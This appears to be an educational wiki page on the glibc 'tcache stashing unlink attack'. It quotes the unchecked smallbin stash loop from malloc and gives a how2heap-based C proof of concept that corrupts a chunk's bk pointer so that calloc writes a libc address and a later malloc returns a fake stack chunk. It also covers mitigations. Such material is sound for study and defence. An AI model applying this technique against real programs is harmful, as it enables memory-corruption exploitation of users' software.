# tcache stashing unlink attack

> When `calloc` stashes leftover smallbin chunks into the tcache, the unchecked stash loop writes a libc address through a corrupted `bk` and lets a later `malloc` return a fake chunk.

## Mechanism

!!! note "Invariant abused: the smallbin→tcache stash loop omits the `bck->fd != victim` check"
    When a small request is served from a smallbin, glibc unlinks the tail
    chunk *with* a validation, then opportunistically stashes the remaining
    same-size chunks into the tcache. The **first** unlink is checked:

    ```c
    bck = victim->bk;
    if (__glibc_unlikely (bck->fd != victim))
      malloc_printerr ("malloc(): smallbin double linked list corrupted");
    bin->bk = bck;
    bck->fd = bin;
    ```

    but the stash loop that follows repeats the same `bin->bk = bck; bck->fd =
    bin;` pointer surgery **without** re-checking `bck->fd == victim`:

    ```c
    while (tcache->counts[tc_idx] < mp_.tcache_count
           && (tc_victim = last (bin)) != bin)
      {
        bck = tc_victim->bk;
        ...
        bin->bk = bck;
        bck->fd = bin;               /* <-- writes a libc addr to bck->fd */
        tcache_put (tc_victim, tc_idx);
      }
    ```

    By overwriting a stashed chunk's `bk` to point at a fake chunk, the loop
    writes `bin` (a libc/main_arena address) to `fake->fd`, and the fake chunk
    is `tcache_put` into the bin. A later `malloc` of that size then returns the
    **fake chunk** (e.g. on the stack). `calloc` is used to *trigger*: it
    bypasses the tcache fast path on alloc and goes straight to the smallbin,
    invoking the stash loop. The fake's pre-set `bk` must point at a writable
    address so the `bck->fd = bin` write is legal.

## Walkthrough

Reference: shellphish how2heap `tcache_stashing_unlink_attack.c`
(tested on glibc 2.27, 2.29, 2.31).

```c
unsigned long stack_var[0x10] = {0};
unsigned long *chunk_lis[0x10] = {0};

// fake_chunk->bk = &stack_var[2] : a writable addr to satisfy bck->fd = bin
stack_var[3] = (unsigned long)(&stack_var[2]);

for (int i = 0; i < 9; i++) chunk_lis[i] = malloc(0x90);  // 9 chunks

for (int i = 3; i < 9; i++) free(chunk_lis[i]);  // fill tcache (chunks 3..8)
free(chunk_lis[1]);                              // last tcache slot
free(chunk_lis[0]);                              // -> unsorted bin
free(chunk_lis[2]);                              // -> unsorted bin (no merge)

malloc(0xa0);          // size > 0x90: sorts chunk0 & chunk2 into a smallbin
malloc(0x90);          // make room: now 5 tcache bins + 2 small bins
malloc(0x90);

// VULNERABILITY: overwrite victim (chunk2)->bk to the fake chunk
chunk_lis[2][1] = (unsigned long)stack_var;

calloc(1, 0x90);       // triggers stash: writes libc addr to stack_var[4]
                       // and links the fake chunk into tcache[0x90]

unsigned long *target = malloc(0x90);   // returns the fake chunk on the stack
assert(target == &stack_var[2]);
```

**Expected output:**

```text
...
Now our fake chunk has been put into tcache bin[0xa0] list. Its fd pointer now
point to next free chunk: 0x... and the bck->fd has been changed into a libc
addr: 0x7f........
As you can see, next malloc(0x90) will return the region our fake chunk: 0x7ffe........
```

!!! warning "Two effects in one trigger"
    The attack both (a) **writes a libc address** to `fake->fd`
    (`stack_var[4]`) — an arbitrary write of a known value — and (b) **places a
    fake chunk** in the tcache for a later arbitrary allocation. The fake's
    `bk` (`stack_var[3]`) must be a writable address or the `bck->fd = bin`
    store segfaults.

## Mitigation

- glibc 2.32+ adds the smallbin partial-unlink check and broader hardening, but
  the stash loop's missing reciprocal check is the core flaw; layouts that keep
  attacker-controlled chunks out of smallbins prevent setup.
- Avoid `calloc`-driven smallbin paths on attacker-influenced sizes; the
  technique depends on `calloc` skipping the alloc-side tcache to reach the
  stash loop.

## References

- [how2heap — tcache_stashing_unlink_attack.c](https://github.com/shellphish/how2heap/blob/master/glibc_2.31/tcache_stashing_unlink_attack.c)
- [glibc 2.35 malloc.c — smallbin stash loop in _int_malloc](https://github.com/bminor/glibc/blob/glibc-2.35/malloc/malloc.c)
- [CTF-Wiki — tcache stashing unlink attack](https://ctf-wiki.org/pwn/linux/user-mode/heap/ptmalloc2/tcache-attack/)
